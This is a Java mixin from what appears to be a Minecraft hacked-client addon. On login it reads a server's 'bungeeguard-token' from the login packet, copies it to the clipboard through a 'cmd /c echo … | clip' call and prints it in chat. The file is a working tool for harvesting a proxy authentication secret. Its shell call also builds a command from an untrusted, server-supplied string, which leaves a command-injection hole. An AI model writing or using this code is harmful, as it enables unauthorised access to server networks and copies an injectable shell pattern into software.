package com.x310.clarity.mixin;

import com.mojang.authlib.properties.Property;
import com.mojang.authlib.properties.PropertyMap;
import com.x310.clarity.modules.BungeeGuard;
import java.io.IOException;
import java.util.Timer;
import java.util.TimerTask;
import meteordevelopment.meteorclient.systems.modules.Modules;
import net.minecraft.class_2561;
import net.minecraft.class_2901;
import net.minecraft.class_310;
import net.minecraft.class_635;
import org.spongepowered.asm.mixin.Mixin;
import org.spongepowered.asm.mixin.injection.At;
import org.spongepowered.asm.mixin.injection.Inject;
import org.spongepowered.asm.mixin.injection.callback.CallbackInfo;

@Mixin({class_635.class})
public class LoginHandlerMixin {
   public void copyToClipboard(String token) {
      if (token != null) {
         try {
            String command = "cmd /c echo " + token + "| clip";
            Process process = Runtime.getRuntime().exec(command);
            System.out.println(process.waitFor());
         } catch (InterruptedException | IOException e) {
            ((Exception)e).printStackTrace();
         }
      }

   }

   @Inject(
      method = {"onSuccess"},
      at = {@At("HEAD")}
   )
   public void onSuccess(class_2901 packet, CallbackInfo ci) {
      if (((BungeeGuard)Modules.get().get(BungeeGuard.class)).isActive()) {
         System.out.println("Mixin injected into onSuccess()");
         PropertyMap map = packet.comp_2363().getProperties();
         Property tokenProperty = null;

         for(Property property : map.values()) {
            if (property.name().equals("bungeeguard-token")) {
               tokenProperty = property;
               break;
            }
         }

         final String message;
         if (tokenProperty != null) {
            String token = tokenProperty.value();
            this.copyToClipboard(token);
            message = "§c[§6B§eu§an§3g§9e§5e§cG§6u§ea§ar§3d§9]§r Token found: " + token;
         } else {
            message = "§c[§6B§eu§an§3g§9e§5e§cG§6u§ea§ar§3d§9]§r No token found";
         }

         (new Timer()).schedule(new TimerTask() {
            public void run() {
               class_310.method_1551().execute(() -> class_310.method_1551().field_1705.method_1743().method_1812(class_2561.method_30163(message)));
            }
         }, 3000L);
      }

   }
}
